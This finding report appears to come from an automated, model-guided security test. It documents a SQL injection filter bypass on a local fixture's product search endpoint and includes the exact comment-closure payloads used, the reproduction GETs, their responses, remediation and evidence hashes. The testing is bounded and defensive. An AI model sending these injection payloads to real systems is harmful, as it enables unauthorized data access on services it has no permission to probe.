# Finding report: Route observed: /rest/products/search

- Candidate: `toolroute-4bf8fc031b1181b7edc9b9ea433ac5a4`
- Target: `http://127.0.0.1:3007/rest/products/search`
- Owner review: VALID at 2026-12-18T05:29:52.115440+00:00
- Report basis: saved artifacts present at that review

## Executive summary

Owner validated a read-only SQL query filter bypass: one normal search result, a SQLite error from malformed syntax, and 56 results from comment closure. Ghauri was inconclusive under its request cap; the complete saved lineage supports the separate native proof.

## Model-guided attack chain and observations

1. Discovery: ffuf observed the exact route with HTTP 200; 1 request(s). Run `tool-1afeaed2f293c428310d933dbd800e4d`.
2. Model-proposed baseline_control: The candidate tool_route will produce a different response compared to an invalid control when queried at the target URL. Owner approved the exact plan, then Goblin recorded 2 request(s). Experiment `exp-fb5be93a6831866a102f6e3abc9190bc712197e8c3e025cb`; run `tool-45ebf7fa44b32f53040d50922e0edc34`.
3. Model-proposed browser: The browser context will capture a different response when queried at the target URL compared to the baseline control. Owner approved the exact plan, then Goblin recorded 1 request(s). Experiment `exp-0495f8ee2663b6bdf06c422863890d61478273e7e1546a09`; run `tool-3d1db605efb9ac1f06f9141c5b04abe7`.
4. Model-proposed burp: Replaying the narrowed request pair with the specified query parameter will result in a different response compared to the baseline control. Owner approved the exact plan, then Goblin recorded 2 request(s). Experiment `exp-7f87500e04954ab2cf2255ef56ae8162af61049d38ef1cec`; run `tool-e10de8dc433969dcc3528304a8c58ca1`.
5. Model-proposed ghauri: Testing the parameter 'q' in the URL 'http://127.0.0.1:3007/rest/products/search' will reveal a SQL injection signal. Owner approved the exact plan, then Goblin recorded 12 request(s). Experiment `exp-4e0dd2ffab16395e0926ee35f2036e4de70d0c70a4dc16a8`; run `tool-06fbae568b83b5a12527d0befe8de501`.
6. ghauri scanner outcome: inconclusive; blocked requests 69. An inconclusive scan is not finding proof.
7. Baseline/control evidence: candidate HTTP 200; invalid child HTTP 500; candidate body SHA-256 `fb34579b20469c4cecc36101c1f084c07963b8aac2c7aae8a4124702c4e2bb15`.
8. Browser evidence: HTTP 200; authenticated=false; body SHA-256 `fb34579b20469c4cecc36101c1f084c07963b8aac2c7aae8a4124702c4e2bb15`.
9. Burp Proxy replay: candidate HTTP 200; invalid child HTTP 500; observation differential; candidate body SHA-256 `fb34579b20469c4cecc36101c1f084c07963b8aac2c7aae8a4124702c4e2bb15`.
10. Native query validation: ordinary value HTTP 200 with 1 result(s); malformed syntax HTTP 500 with SQLITE_ERROR; comment closure HTTP 200 with 56 result(s). Three exact GETs, no gateway blocks. Artifact `query-validation`.

## Reproduction

1. Send unauthenticated read-only `GET http://127.0.0.1:3007/rest/products/search?q=orange`; observe HTTP 200, 1 JSON result(s); body SHA-256 `9058ee7e8f1406cba660779dde8a9ec84e8caaf60bf31117551d6f29635ca66b`.
2. Send unauthenticated read-only `GET http://127.0.0.1:3007/rest/products/search?q=%27%29%29`; observe HTTP 500, SQLITE_ERROR; body SHA-256 `ab786d4c67b44a133e1449596df68717ddfbb00bb87032f0aeca77a254a3c289`.
3. Send unauthenticated read-only `GET http://127.0.0.1:3007/rest/products/search?q=%27%29%29--`; observe HTTP 200, 56 JSON result(s); body SHA-256 `9b59aad6220dc071bada403ca41e98a66ccb0c1245fde31072a8f081b2007a93`.

## Impact

An unauthenticated reader can alter the product search with SQL syntax and retrieve additional rows through the same endpoint. This proves a read-only filter bypass on this fixture; credential access or account takeover was not tested.

## Remediation and retest

Use parameterized SQL queries for the search term, reject malformed query syntax, and enforce authorization on rows that should not be public. Retest the same three bounded GETs and confirm that the malformed and comment-closure values cannot expand the result set.

## Evidence integrity

| Artifact ID | Kind | SHA-256 |
| --- | --- | --- |
| `route-117ca6c6041aee9f5264329cd9b5e6dd` | tool_route | `fcfcb5001268bc99efbe3ce6a6d9d732c971725ea5e6b44dbbb4a6894cf4b92b` |
| `baseline-control` | baseline_control | `7a4446360d82439fc049d37e959797e3178021abad68b66888f043bc524e338f` |
| `exp-result-fb5be93a6831866a102f6e3abc9190bc712197e8c3e025cb` | experiment_result | `103266e14b79ae498090300100a58908e28f47568726825321dd15b5abd6007f` |
| `browser-context` | browser_context | `6a1721561af84658e4b78c2dfc9bc8a20ee18ea17751cc2731aadbff523a3801` |
| `exp-result-0495f8ee2663b6bdf06c422863890d61478273e7e1546a09` | experiment_result | `701b9d50480ddbf8392c39e8efaee36f487123413082c9f534683e9ef046889d` |
| `burp-automated` | automated_burp_observation | `c22909c43ad9809983d3927d7e27feabd1952ca8c0b0fc811ed3f809c3092b45` |
| `exp-result-7f87500e04954ab2cf2255ef56ae8162af61049d38ef1cec` | experiment_result | `02cb25ee547123f023672595ae4fe2ec4ff693518a6798d581816de9af847f68` |
| `ghauri-automated` | automated_proof_observation | `4b29b4135d4a16dff812897d31bc62be443fcabd152d754720a6aa0a9cdd9fb4` |
| `exp-result-4e0dd2ffab16395e0926ee35f2036e4de70d0c70a4dc16a8` | experiment_result | `29fe0a6e48cb43094aa8cd437bc1bd0e90ac74eae8dbdb1a82cfc6f035f8708e` |
| `query-validation` | automated_proof_observation | `6082dcaccce8758c590e60afd3462e15aa2523ead755a956768b0196b8ac0c68` |

## Limits

This report describes recorded requests and owner-reviewed observations. An owner classification and tool differential do not by themselves prove a broader exploit or establish impact on other targets. Review the exact saved artifacts and adapt the impact statement to the program before submission.
